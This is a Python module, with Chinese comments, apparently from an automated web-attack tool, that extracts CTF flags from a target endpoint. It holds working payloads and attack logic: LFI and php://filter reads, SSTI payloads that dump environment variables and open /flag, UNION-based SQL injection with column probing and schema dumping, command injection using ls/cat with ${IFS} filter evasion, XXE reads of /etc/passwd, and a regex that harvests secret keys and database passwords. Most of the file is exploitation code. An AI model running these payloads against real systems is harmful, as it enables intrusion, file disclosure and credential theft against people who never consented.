#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CTF 专属受控只读提取器与旗标审计模块（与纯黑盒 safe_proof 解耦）。

仅在显式 `--ctf` / `profile == "ctf"`（`mode == "ctf_extract"`）下由 `deep_verify` 与 `l2_execute`
调用；默认纯黑盒 `safe_proof` 绝不触发本模块的主动读取与元数据枚举逻辑。
"""
from __future__ import annotations

import html
import json
import os
import re

try:
    from . import contracts, state
except ImportError:
    import contracts  # type: ignore[no-redef]
    import state  # type: ignore[no-redef]

import evidence_assert  # noqa: E402

LFI_FILTER_PREFIX = "php://filter/convert.base64-encode/resource="
LFI_CTF_PAYLOADS = (
    "/flag",
    "../../../../flag",
    "/flag.txt",
    "../../../../flag.txt",
    "/app/flag",
    "/app/flag.txt",
    "php://filter/convert.base64-encode/resource=/flag",
    "php://filter/convert.base64-encode/resource=flag.php",
    "php://filter/convert.base64-encode/resource=index.php",
)
SSTI_CTF_PAYLOADS = (
    "{{config.items()}}",
    "{{cycler.__init__.__globals__.os.environ}}",
    "{{cycler.__init__.__globals__.__builtins__.open('/flag').read()}}",
    "{{request.application.__globals__.__builtins__.open('/flag').read()}}",
)
SQLI_CLOSE_PAIRS = (
    ("'", "-- -"), ("'", "#"),
    ('"', "-- -"), ('"', "#"),
    ("')", "-- -"), ("')", "#"),
    ('")', "-- -"), ('")', "#"),
    ("1", "-- -"), ("1", "#"),
)
SQLI_META_QUERIES = (
    ("sqlite",
     "(SELECT group_concat(name || ':' || sql, ' | ') FROM sqlite_master WHERE type='table')"),
    ("mysql",
     "(SELECT GROUP_CONCAT(CONCAT(table_name, ':', column_name) SEPARATOR ' | ') "
     "FROM information_schema.columns WHERE table_schema=DATABASE())"),
    ("pgsql",
     "(SELECT string_agg(table_name || ':' || column_name, ' | ') "
     "FROM information_schema.columns WHERE table_schema=current_schema())"),
)
_SQL_KEYWORDS = frozenset({
    "primary", "foreign", "unique", "check", "constraint", "key", "create",
    "table", "select", "from", "where", "index", "default", "null", "not",
})
_CMDI_SEPARATORS = (";", "|", "||", "&&", "\n")
_L0_SCRIPT_EXT_RE = re.compile(r"\.(?:php\d?|phtml|phar|py|rb|pl|sh|jsp|aspx?|cgi)\Z", re.I)
_INCLUDE_PATH_RE = re.compile(
    r"""(?:include(?:_once)?|require(?:_once)?|file_get_contents|readfile|fopen)\s*\(?\s*"""
    r"""['"]([^'"\r\n]{1,120}\.(?:php\d?|phtml|phar|inc|py|rb|pl|txt|json|ya?ml|conf|cfg|ini))['"]""",
    re.I,
)
_GENERIC_FILE_PATH_RE = re.compile(
    r"""['"]([A-Za-z0-9_./-]{1,120}\.(?:php\d?|phtml|phar|inc|py|rb|pl|txt|json|ya?ml|conf|cfg|ini))['"]""",
    re.I,
)
_SOURCE_PARAM_CLUE_RE = re.compile(
    r"""(?:\$_(?:GET|POST|REQUEST)\s*\[\s*['"]([A-Za-z0-9_.-]{1,40})['"]\s*\]|"""
    r"""request\.(?:args|form|values|json)\.get\(\s*['"]([A-Za-z0-9_.-]{1,40})['"]|"""
    r"""\breq\.(?:query|body)\.([A-Za-z0-9_]{1,40})\b)"""
)
_SECRET_ASSIGN_RE = re.compile(
    r"""(?P<name>(?:SECRET_KEY|JWT_SECRET|APP_SECRET|SIGNING_KEY|DB_PASSWORD|DB_PASS|"""
    r"""DB_USER|DB_DSN|DATABASE_URL|MYSQL_PASSWORD|POSTGRES_PASSWORD|API_KEY|ACCESS_KEY)[A-Z0-9_]*)"""
    r"""\s*[:=]\s*['"](?P<value>[^'"\r\n]{4,128})['"]""",
    re.I,
)
_STYLE_SCRIPT_BLOCK_RE = re.compile(r"<(?:style|script)\b[^>]*>.*?</(?:style|script)>", re.I | re.S)
_URI_SCHEME_PREFIXES = frozenset({
    "http", "https", "data", "mailto", "javascript", "blob", "about", "tel", "urn", "ws", "wss",
})


def extract_file_clues(text: str) -> list[str]:
    """从响应/源码文本抽取引用到的相对/绝对文件路径（有界去重）。"""
    if not isinstance(text, str) or not text:
        return []
    out, seen = [], set()
    for rx in (_INCLUDE_PATH_RE, _GENERIC_FILE_PATH_RE):
        for m in rx.finditer(text):
            raw = str(m.group(1) or "").strip().replace("\\", "/")
            if not raw or len(raw) > 120 or raw.lower().startswith(("http://", "https://")):
                continue
            if raw not in seen:
                seen.add(raw)
                out.append(raw)
            if len(out) >= 12:
                return out
    return out


def extract_ctf_text_clues(txt: str) -> tuple[list[str], list[str], list[tuple[str, str]]]:
    """从单段 CTF 响应或解码源码中抽取参数线索、文件线索与密钥赋值对。"""
    params: list[str] = []
    secrets_found: list[tuple[str, str]] = []
    if not isinstance(txt, str) or not txt:
        return params, [], secrets_found
    for cm in _SOURCE_PARAM_CLUE_RE.finditer(txt):
        p = next((g.strip() for g in cm.groups() if g and g.strip()), "")
        if p and p not in params:
            params.append(p)
    files = extract_file_clues(txt)
    for sm in _SECRET_ASSIGN_RE.finditer(txt):
        name = str(sm.group("name") or "").strip()
        val = str(sm.group("value") or "").strip()
        if name and val and (name, val) not in secrets_found:
            secrets_found.append((name, val))
    return params, files, secrets_found


def same_origin_l0_script_targets(task: dict, rundir: str | None) -> list[str]:
    """从同源 l0_endpoints.json 观测到的脚本路径派生有界候选（basename/相对路径/../ 相对路径）。"""
    if not rundir or not isinstance(task, dict):
        return []
    endpoint = str(task.get("endpoint") or "")
    origin = contracts.url_origin(endpoint)
    if not origin:
        return []
    try:
        rows = state.read(rundir, "l0")
    except Exception:                                             # noqa: BLE001
        return []
    if not isinstance(rows, list):
        return []
    task_dir = contracts.url_path(endpoint).rsplit("/", 1)[0] or "/"
    out, seen = [], set()

    def _add(path_s: str) -> None:
        p = str(path_s or "").strip().replace("\\", "/")
        if not p:
            return
        while p.startswith("./"):
            p = p[2:]
        p = p.lstrip("/")
        if not p or len(p) > 120:
            return
        parts = [x for x in p.split("/") if x not in ("", ".")]
        if not parts or p.count("..") > 2:
            return
        p = "/".join(parts)
        if p not in seen:
            seen.add(p)
            out.append(p)

    def _rel(target: str, base_dir: str) -> str:
        t = [x for x in target.strip("/").split("/") if x]
        b = [x for x in base_dir.strip("/").split("/") if x]
        i = 0
        while i < len(t) and i < len(b) and t[i] == b[i]:
            i += 1
        rel = [".."] * (len(b) - i) + t[i:]
        return "/".join(rel)

    primary: list[str] = []
    for row in rows:
        if not isinstance(row, dict):
            continue
        url = str(row.get("url") or row.get("endpoint") or "").strip()
        if not url or contracts.url_origin(url) != origin:
            continue
        path = contracts.url_path(url).lstrip("/")
        if not path or not _L0_SCRIPT_EXT_RE.search(path):
            continue
        base = path.rsplit("/", 1)[-1]
        for cand in (base, path, _rel(path, task_dir)):
            if cand:
                before = len(out)
                _add(cand)
                if len(out) > before:
                    primary.append(out[-1])

    for p in list(primary):
        if not p.startswith(".."):
            _add(f"../{p}")
    for p in list(primary):
        if not p.startswith(".."):
            _add(f"../../{p}")
    return out[:16]


def lfi_ctf_payloads(task: dict, rundir: str | None) -> list[str]:
    out, seen = [], set()

    def _add(pl: str) -> None:
        if isinstance(pl, str) and pl and pl not in seen:
            seen.add(pl)
            out.append(pl)

    for target in same_origin_l0_script_targets(task, rundir):
        _add(LFI_FILTER_PREFIX + target)
    for pl in LFI_CTF_PAYLOADS:
        _add(pl)
    return out[:20]


def lfi_relative_dir_prefix(payload: str) -> str:
    """提取 LFI 探测值（含 php://filter resource=）中生效的 ./ 或 ../ 相对目录前缀。"""
    s = str(payload or "").strip()
    if not s:
        return ""
    if s.startswith("php://"):
        marker = "resource="
        idx = s.find(marker)
        if idx < 0:
            return ""
        s = s[idx + len(marker):]
    m = re.match(r"^((?:\.\./|\./)+)", s)
    return m.group(1) if m else ""


def lfi_enqueue_ctf_followups(
    payload: str,
    clue_paths,
    *,
    seen_values: set[str],
    queued_values: set[str],
    queue: list[tuple[str, int]],
    followups: int,
    max_followups: int = 4,
) -> int:
    """将 LFI 源码回显中发现的包含文件路径加入下一跳 CTF 跟进队列。"""
    rel_prefix = lfi_relative_dir_prefix(payload)
    for path in clue_paths or ():
        target = str(path or "").strip()
        if not target:
            continue
        cand_paths = [target]
        if rel_prefix and not target.startswith(("/", "./", "../", "php://", "file://")):
            cand_paths.append(rel_prefix + target)
        for cand in cand_paths:
            follow_pl = cand if cand.startswith("php://") else (LFI_FILTER_PREFIX + cand)
            if follow_pl in seen_values or follow_pl in queued_values:
                continue
            queued_values.add(follow_pl)
            queue.append((follow_pl, 1))
            followups += 1
            if followups >= max_followups:
                return followups
    return followups


def probe_has_ctf_flag(probe: dict, runtime: dict) -> bool:
    body = str((probe or {}).get("body") or "")
    if not body:
        return False
    return bool(evidence_assert.detect_ctf_flag(
        body, profile="ctf", flag_regex=(runtime or {}).get("flag_regex"),
    ))


def _strip_html_noise_blocks(raw: str) -> str:
    if not isinstance(raw, str) or not raw:
        return ""
    return _STYLE_SCRIPT_BLOCK_RE.sub(" ", html.unescape(raw))


def sql_metadata_candidates(
    body: str, *, max_tables: int = 5, baseline_body: str = "",
) -> list[tuple[str, str]]:
    """从元数据查询响应解析 (table, column)：扣减基线 HTML/CSS 噪声，支持标准视图与 SQLite CREATE 语句。"""
    if not isinstance(body, str) or not body:
        return []
    text = _strip_html_noise_blocks(body)
    baseline_pairs: set[tuple[str, str]] = set()
    if isinstance(baseline_body, str) and baseline_body:
        base_text = _strip_html_noise_blocks(baseline_body)
        for bm in re.finditer(r"\b([A-Za-z_][A-Za-z0-9_]{0,40})\s*:\s*([A-Za-z_][A-Za-z0-9_]{0,40})\b", base_text):
            baseline_pairs.add((bm.group(1).lower(), bm.group(2).lower()))

    table_cols: dict[str, list[str]] = {}

    def _add(table, col, *, from_ddl: bool = False) -> None:
        t = str(table or "").strip()
        c = str(col or "").strip()
        if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]{0,40}", t):
            return
        if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]{0,40}", c):
            return
        tl, cl = t.lower(), c.lower()
        if tl in _SQL_KEYWORDS or cl in _SQL_KEYWORDS:
            return
        if not from_ddl:
            if tl in _URI_SCHEME_PREFIXES:
                return
            if (tl, cl) in baseline_pairs:
                return
        cols = table_cols.setdefault(t, [])
        if c not in cols:
            cols.append(c)

    for m in re.finditer(r"\b([A-Za-z_][A-Za-z0-9_]{0,40})\s*:\s*([A-Za-z_][A-Za-z0-9_]{0,40})\b", text):
        _add(m.group(1), m.group(2), from_ddl=False)

    for m in re.finditer(
        r"CREATE\s+TABLE\s+(?:IF\s+NOT\s+EXISTS\s+)?[`\"\[]?([A-Za-z_][A-Za-z0-9_]*)[`\"\]]?\s*\(",
        text, re.I,
    ):
        table = m.group(1)
        start = m.end() - 1
        depth, end = 0, None
        for idx in range(start, min(len(text), start + 4000)):
            ch = text[idx]
            if ch == "(":
                depth += 1
            elif ch == ")":
                depth -= 1
                if depth == 0:
                    end = idx
                    break
        if end is None:
            continue
        inner = text[start + 1:end]
        parts, cur, d = [], [], 0
        for ch in inner:
            if ch == "(":
                d += 1
            elif ch == ")":
                d = max(0, d - 1)
            if ch == "," and d == 0:
                parts.append("".join(cur))
                cur = []
            else:
                cur.append(ch)
        if cur:
            parts.append("".join(cur))
        for part in parts:
            part = part.strip()
            if not part:
                continue
            m2 = re.match(r"""[`"\[]?([A-Za-z_][A-Za-z0-9_]*)[`"\]]?\s+""", part)
            if m2:
                _add(table, m2.group(1), from_ddl=True)
    if not table_cols:
        return []
    tier0_re = re.compile(r"(?:flag|secret|token|pass|pwd|cred|key|priv)", re.I)
    tier1_re = re.compile(r"(?:auth|session|config|admin|note|content|message|data|value|text)", re.I)
    scored, order = [], 0
    for table, cols in table_cols.items():
        for col in cols:
            if tier0_re.search(col):
                sens = 0
            elif tier1_re.search(col):
                sens = 1
            elif tier0_re.search(table) or tier1_re.search(table):
                sens = 2
            else:
                sens = 3
            scored.append((sens, order, table, col))
            order += 1
    scored.sort()
    out, tables, per_table = [], [], {}
    for _, _, table, col in scored:
        if table not in tables:
            if len(tables) >= max_tables:
                continue
            tables.append(table)
        if per_table.get(table, 0) >= 2:
            continue
        per_table[table] = per_table.get(table, 0) + 1
        out.append((table, col))
        if len(out) >= 10:
            break
    return out


def sqli_union_extract(
    task: dict,
    runtime: dict,
    mode: str,
    *,
    endpoint: str,
    method: str,
    param: str,
    base_probe: dict | None,
    attempts_out: list[dict] | None,
    send_probe_fn,
    assess_and_commit_fn,
    load_confirmed_vector_fn,
    is_sqli_error_fn,
    scrub_sqli_echo_fn,
) -> dict | None:
    """ctf_extract 通用 UNION 提取器：动态列数 + 标准元数据查表 + 精确列数读取（<=28 次探测）。"""
    if mode != "ctf_extract":
        return None
    rundir = runtime.get("rundir")
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]
    budget = [28]

    def _send(value: str, phase: str):
        if budget[0] <= 0:
            return None
        budget[0] -= 1
        return send_probe_fn(
            req_fn, audit_fn, rundir, task,
            method=method, endpoint=endpoint, param=param,
            value=value, source="deep_verify:sqli_union", phase=phase,
        )

    pair = None
    fallback_pair = None
    close_pairs = list(SQLI_CLOSE_PAIRS)
    cvec = load_confirmed_vector_fn(task, rundir, expected_attack="sqli")
    cv_pref = cvec.get("close_prefix")
    cv_suff = cvec.get("close_suffix")
    if isinstance(cv_pref, str) and cv_pref:
        preferred = [
            cp for cp in close_pairs
            if cp[0] == cv_pref and (not cv_suff or cp[1] == cv_suff)
        ] + [cp for cp in close_pairs if cp[0] == cv_pref]
        seen_cp = set()
        ordered_cp = []
        for cp in preferred + close_pairs:
            if cp not in seen_cp:
                seen_cp.add(cp)
                ordered_cp.append(cp)
        close_pairs = ordered_cp
    for prefix, suffix in close_pairs:
        if budget[0] <= 0:
            break
        val = prefix + " OR 1=1" + suffix
        pr = _send(val, "union_closure")
        if pr is None or is_sqli_error_fn(pr):
            continue
        if fallback_pair is None:
            fallback_pair = (prefix, suffix)
        changed = True
        if isinstance(base_probe, dict):
            changed = (
                pr.get("status") != base_probe.get("status")
                or pr.get("body") != base_probe.get("body")
            )
        if changed:
            pair = (prefix, suffix)
            break
    if pair is None:
        pair = fallback_pair
    if pair is None:
        return None
    prefix, suffix = pair

    page_noise_body = str((base_probe or {}).get("body") or "")

    def _col_probe_val(cand_n: int) -> str:
        return prefix + " UNION SELECT " + ",".join(["NULL"] * cand_n) + suffix

    n = None
    chosen_probe = None
    for cand_n in range(1, 9):
        if budget[0] <= 0:
            break
        val = _col_probe_val(cand_n)
        pr = _send(val, "union_columns")
        if pr is None or is_sqli_error_fn(pr):
            continue
        n = cand_n
        chosen_probe = pr
        break
    if n is None:
        return None
    if not page_noise_body and chosen_probe is not None:
        page_noise_body = str(chosen_probe.get("body") or "")

    k = None
    markers = ["parallax_col_%d" % idx for idx in range(1, n + 1)]
    val = prefix + " UNION SELECT " + ",".join("'%s'" % m for m in markers) + suffix
    pr = _send(val, "union_echo")
    if pr is not None:
        if not page_noise_body:
            page_noise_body = str(pr.get("body") or "")
        visible = scrub_sqli_echo_fn(pr["body"], val)
        visible_cols = [idx for idx, marker in enumerate(markers, 1) if marker in visible]
        if visible_cols:
            k = next((idx for idx in visible_cols if idx > 1), visible_cols[0])
    if k is None and pr is not None:
        for idx in range(1, n + 1):
            if budget[0] <= 0:
                break
            cols = ["NULL"] * n
            cols[idx - 1] = "'parallax_echo_probe'"
            val2 = prefix + " UNION SELECT " + ",".join(cols) + suffix
            pr2 = _send(val2, "union_echo_col")
            if pr2 is not None and "parallax_echo_probe" in scrub_sqli_echo_fn(pr2["body"], val2):
                k = idx
                pr = pr2
                break
    if k is None:
        k = 1

    candidates: list[tuple[str, str]] = []
    for _dialect, query in SQLI_META_QUERIES:
        if budget[0] <= 0:
            break
        cols = ["NULL"] * n
        cols[k - 1] = query
        val = prefix + " UNION SELECT " + ",".join(cols) + suffix
        pr = _send(val, "union_meta")
        if pr is None or is_sqli_error_fn(pr):
            continue
        parsed = sql_metadata_candidates(pr["body"], baseline_body=page_noise_body)
        if parsed:
            candidates = parsed
            break
    if not candidates:
        return None

    for table, col in candidates:
        if budget[0] <= 0:
            break
        cols = ["NULL"] * n
        cols[k - 1] = "%s.%s" % (table, col)
        val = prefix + " UNION SELECT " + ",".join(cols) + " FROM " + table + suffix
        pr = _send(val, "union_read")
        if pr is None or not probe_has_ctf_flag(pr, runtime):
            continue
        finding, _ = assess_and_commit_fn(
            task, runtime, attack="sqli", assert_kind="sqli", mode=mode,
            endpoint=endpoint, method=method, probe=pr,
            title=f"SQL 注入（通用元数据提取）：{endpoint} 参数 {param}",
            source_tag="sqli_union", param=param, attempts_out=attempts_out,
        )
        if finding is not None:
            return finding
    return None


def ssti_ctf_extract(
    task: dict,
    runtime: dict,
    mode: str,
    *,
    endpoint: str,
    method: str,
    param: str,
    best_safe_finding: dict | None,
    attempts_out: list[dict] | None,
    send_probe_fn,
    update_wm_clues_fn,
    assess_and_commit_fn,
    is_goal_satisfied_fn,
) -> tuple[dict | None, bool]:
    """在 SSTI 算术探针之后执行有界 CTF 环境/旗标只读提取；返回 (best_finding, satisfied)。"""
    rundir = runtime.get("rundir")
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]
    best = best_safe_finding
    for pl in SSTI_CTF_PAYLOADS:
        probe = send_probe_fn(
            req_fn, audit_fn, rundir, task,
            method=method, endpoint=endpoint, param=param,
            value=pl, source="deep_verify:ssti_ctf", phase="ctf_extract",
        )
        if probe is None:
            continue
        update_wm_clues_fn(rundir, task, body_text=probe["body"], mode=mode)
        finding, _ = assess_and_commit_fn(
            task, runtime, attack="ssti", mode=mode, endpoint=endpoint, method=method,
            probe=probe, title=f"SSTI（CTF 提取）：{endpoint} 参数 {param}",
            source_tag="ssti_ctf", attempts_out=attempts_out,
        )
        if finding is not None:
            if is_goal_satisfied_fn(finding, mode):
                return finding, True
            best = best or finding
    return best, False


def cmdi_target_paths(task: dict, rundir: str | None) -> list[str]:
    out, seen = [], set()

    def _add(raw) -> None:
        p = str(raw or "").strip().replace("\\", "/")
        if not p or len(p) > 80:
            return
        if not re.fullmatch(r"[A-Za-z0-9_./-]{1,80}", p) or p.startswith("-"):
            return
        if p not in seen:
            seen.add(p)
            out.append(p)

    if rundir:
        try:
            wm = state.get_task_working_memory(rundir, state.root_task_id_of(task))
            if isinstance(wm, dict):
                for p in (wm.get("known_paths") or ()):
                    _add(p)
        except Exception:                                         # noqa: BLE001
            pass
    for p in same_origin_l0_script_targets(task, rundir):
        _add(p)
    return out[:6]


def cmdi_parse_listing(body: str, *, limit: int = 3) -> list[str]:
    out, seen = [], set()
    for line in re.split(r"[\r\n]+", str(body or "")):
        for tok in re.split(r"\s+", line.strip()):
            t = tok.strip("[]*|,;:\"'<>()")
            if not t or t in (".", "..", "total") or t.startswith("-"):
                continue
            if not re.fullmatch(r"[A-Za-z0-9_.-]{1,40}", t) or t in seen:
                continue
            if re.search(r"\.[A-Za-z0-9]{1,8}\Z", t) or re.search(
                r"(?:flag|secret|key|token|pass|config|note|data|readme|source|app)", t, re.I,
            ):
                seen.add(t)
                out.append(t)
                if len(out) >= limit:
                    return out
    return out


def cmdi_ctf_extract(
    task: dict,
    runtime: dict,
    mode: str,
    *,
    endpoint: str,
    method: str,
    param: str,
    working_sep: str | None,
    working_space: str | None,
    best_safe_finding: dict | None,
    attempts_out: list[dict] | None,
    send_probe_fn,
    cmdi_filter_hint_fn,
    update_wm_clues_fn,
    assess_and_commit_fn,
    is_goal_satisfied_fn,
) -> tuple[dict | None, bool]:
    """CMDi 已证实或受阻提示后的有界只读目录/目标文件提取（<=36 次探测）。"""
    rundir = runtime.get("rundir")
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]
    best = best_safe_finding
    seps = list(_CMDI_SEPARATORS)
    if isinstance(working_sep, str) and working_sep:
        if working_sep in seps:
            seps.remove(working_sep)
        seps.insert(0, working_sep)
    base_spaces = [" ", "${IFS}", "$IFS$9"]
    if isinstance(working_space, str) and working_space:
        if working_space in base_spaces:
            base_spaces.remove(working_space)
        base_spaces.insert(0, working_space)
    pref_sp = base_spaces[0]
    budget = [36]

    def _ext_send(value: str, phase: str):
        if budget[0] <= 0:
            return None
        budget[0] -= 1
        return send_probe_fn(
            req_fn, audit_fn, rundir, task,
            method=method, endpoint=endpoint, param=param,
            value=value, source="deep_verify:cmdi_extract", phase=phase,
        )

    targets = cmdi_target_paths(task, rundir)
    tried_targets = set()
    follow_index = 0
    if not targets:
        for listing_cmd in ("ls", f"ls{pref_sp}.."):
            for sep in seps[:3]:
                pr = _ext_send(sep + listing_cmd, "list_dir")
                if pr is None or cmdi_filter_hint_fn(pr):
                    continue
                parsed = cmdi_parse_listing(pr["body"], limit=3)
                if parsed:
                    for item in parsed:
                        if item not in targets:
                            targets.append(item)
                    break
            if targets:
                break

    while follow_index < len(targets) and budget[0] > 0 and len(tried_targets) < 8:
        target = targets[follow_index]
        follow_index += 1
        if target in tried_targets:
            continue
        tried_targets.add(target)
        clue_paths = []
        for sep in seps:
            executed = False
            for space in list(base_spaces):
                if budget[0] <= 0:
                    break
                payload = sep + "cat" + space + target
                pr = _ext_send(payload, "read_target")
                if pr is None:
                    continue
                if probe_has_ctf_flag(pr, runtime):
                    finding, _ = assess_and_commit_fn(
                        task, runtime, attack="cmdi", assert_kind="cmdi", mode=mode,
                        endpoint=endpoint, method=method, probe=pr,
                        title=f"命令注入（受控只读提取）：{endpoint} 参数 {param}",
                        source_tag="cmdi_extract", param=param, attempts_out=attempts_out,
                    )
                    if finding is not None:
                        if is_goal_satisfied_fn(finding, mode):
                            return finding, True
                        return (best or finding), True
                if cmdi_filter_hint_fn(pr):
                    continue
                st = pr.get("status")
                if isinstance(st, int) and st >= 400:
                    continue
                if pr.get("body"):
                    clue_paths = update_wm_clues_fn(
                        rundir, task, body_text=pr["body"], mode=mode,
                    )
                    executed = True
                    break
            if executed:
                break
        for p in (clue_paths or ())[:2]:
            if isinstance(p, str) and p and p not in targets and len(targets) < 8:
                targets.append(p)
    return best, False


def xxe_ctf_extract(
    task: dict,
    runtime: dict,
    mode: str,
    *,
    endpoint: str,
    method: str,
    transports: list[tuple[str, str | None]],
    extract_skels: list[tuple[str, str]],
    best_safe_finding: dict | None,
    last_reason: str,
    attempts_out: list[dict] | None,
    xxe_payload_fn,
    send_xxe_probe_fn,
    decode_b64_fn,
    update_wm_clues_fn,
    assess_and_commit_fn,
    is_goal_satisfied_fn,
) -> tuple[dict | None, str, bool]:
    """XXE CTF 受控文件读取队列：结合同源黑板标签骨架与 php://filter Base64 跟进读取。"""
    rundir = runtime.get("rundir")
    best = best_safe_finding
    targets: list[str] = []
    seen_targets: set[str] = set()

    def _add_target(raw) -> None:
        t = str(raw or "").strip()
        if t and t not in seen_targets:
            seen_targets.add(t)
            targets.append(t)

    def _target_variants(raw_path) -> list[str]:
        p = str(raw_path or "").strip()
        if not p or len(p) > 160:
            return []
        if p.startswith(("php://", "file://")):
            return [p]
        out = [LFI_FILTER_PREFIX + p, p]
        if p.startswith("/"):
            out.append("file://" + p)
        return out

    for script in same_origin_l0_script_targets(task, rundir):
        for cand in _target_variants(script):
            _add_target(cand)
    if rundir:
        try:
            wm = state.get_task_working_memory(rundir, state.root_task_id_of(task))
            if isinstance(wm, dict):
                for p in (wm.get("known_paths") or ()):
                    if isinstance(p, str) and p.strip():
                        for cand in _target_variants(p.strip()):
                            _add_target(cand)
        except Exception:                                         # noqa: BLE001
            pass
    _add_target("file:///etc/passwd")
    initial_targets = targets[:10]
    seen_targets = set(initial_targets)
    queue: list[tuple[str, int]] = [(t, 0) for t in initial_targets]
    followups = 0
    while queue:
        target, depth = queue.pop(0)
        clue_paths: list[str] = []
        templates: list[str] = []
        for skel_rtag, skel_tmpl in extract_skels:
            pl_xml = xxe_payload_fn(target, root_tag=skel_rtag, body_template=skel_tmpl)
            if pl_xml not in templates:
                templates.append(pl_xml)
        for xml in templates:
            for transport, field in transports:
                probe = send_xxe_probe_fn(
                    task, runtime, xml, transport, field,
                    source="deep_verify:xxe_ctf", phase="ctf_extract",
                )
                if probe is None:
                    continue
                decoded_chunks = decode_b64_fn(probe["body"]) if "base64-encode" in target else []
                eval_body = (
                    (probe["body"] + "\n[base64_decoded]\n" + "\n".join(decoded_chunks))[:4096]
                    if decoded_chunks else probe["body"]
                )
                for p in update_wm_clues_fn(rundir, task, body_text=probe["body"], mode=mode) or ():
                    if isinstance(p, str) and p and p not in clue_paths:
                        clue_paths.append(p)
                finding, reason = assess_and_commit_fn(
                    task, runtime, attack="xxe", assert_kind="xxe", mode=mode,
                    endpoint=endpoint, method=method, probe=probe,
                    eval_body=eval_body,
                    commit_body=(eval_body if decoded_chunks else None),
                    title=f"XXE 受控文件读取确认：{endpoint}",
                    source_tag="xxe_ctf", attempts_out=attempts_out,
                )
                last_reason = reason or last_reason
                if finding is not None:
                    if is_goal_satisfied_fn(finding, mode):
                        return finding, last_reason, True
                    best = best or finding
        if depth == 0 and followups < 3:
            for path in clue_paths:
                if followups >= 3:
                    break
                queued = False
                for cand in _target_variants(path):
                    if cand in seen_targets:
                        continue
                    if len(seen_targets) >= 18:
                        break
                    seen_targets.add(cand)
                    queue.append((cand, 1))
                    queued = True
                if queued:
                    followups += 1
    return best, last_reason, False


def extract_verify_script_ctf_flag(rec, *, profile: str = "blackbox", flag_regex=None):
    """从 run_verify_script 工具审计记录中提取非自回显且未被沙箱拦截的 CTF 旗帜与引用列表。"""
    if str(profile or "").strip().lower() != "ctf" or not isinstance(rec, dict):
        return None, []
    rh_raw = rec.get("result_head")
    rh_obj = {}
    if isinstance(rh_raw, str) and rh_raw.strip():
        try:
            parsed = json.loads(rh_raw)
            if isinstance(parsed, dict):
                rh_obj = parsed
        except ValueError:
            rh_obj = {}
    if rh_obj.get("blocked") is True:
        return None, []
    refs = [str(r) for r in (rh_obj.get("evidence_refs") or ()) if isinstance(r, str) and r.strip()]
    args_raw = rec.get("args")
    candidates = []
    if isinstance(rh_obj.get("ctf_flag_value"), str) and rh_obj["ctf_flag_value"].strip():
        candidates.append(rh_obj["ctf_flag_value"].strip())
    for blob in (rec.get("evidence_body"), rh_obj.get("stdout"), rh_raw):
        if isinstance(blob, str) and blob:
            candidates.append(blob)
    for blob in candidates:
        hit = evidence_assert.detect_ctf_flag(blob, profile="ctf", flag_regex=flag_regex)
        if hit and not evidence_assert._request_echoes_ctf_flag(hit, request_args=args_raw):
            return hit, refs
    return None, refs


def log_contains_ctf_flag(log_path, *, profile: str = "blackbox", flag_regex=None) -> bool:
    """检查当前作业审计日志中是否已出现命中的 CTF 旗帜。"""
    if str(profile or "").strip().lower() != "ctf":
        return False
    if not log_path or not os.path.isfile(log_path):
        return False
    try:
        with open(log_path, encoding="utf-8", errors="replace") as fh:
            for raw in fh:
                line = raw.strip()
                if not line:
                    continue
                try:
                    rec = json.loads(line)
                except ValueError:
                    continue
                if not isinstance(rec, dict):
                    continue
                for fld in ("evidence_body", "result_head", "stdout"):
                    val = rec.get(fld)
                    if isinstance(val, str) and val and evidence_assert.detect_ctf_flag(
                        val, profile="ctf", flag_regex=flag_regex,
                    ):
                        return True
    except OSError:
        return False
    return False
